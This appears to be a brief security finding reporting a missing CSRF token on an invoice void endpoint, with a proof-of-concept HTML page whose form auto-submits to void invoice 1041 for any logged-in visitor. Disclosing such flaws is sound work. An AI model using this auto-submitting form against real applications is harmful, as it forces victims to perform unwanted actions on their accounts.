# CSRF on invoice void

The void endpoint has no CSRF token. An attacker can host this page and any logged-in user who visits it will void their invoice:

```html
<form action="https://{{DEMO_HOST}}/t/{{TENANT}}/api/invoices/1041/void" method="POST"></form>
<script>document.forms[0].submit()</script>
```
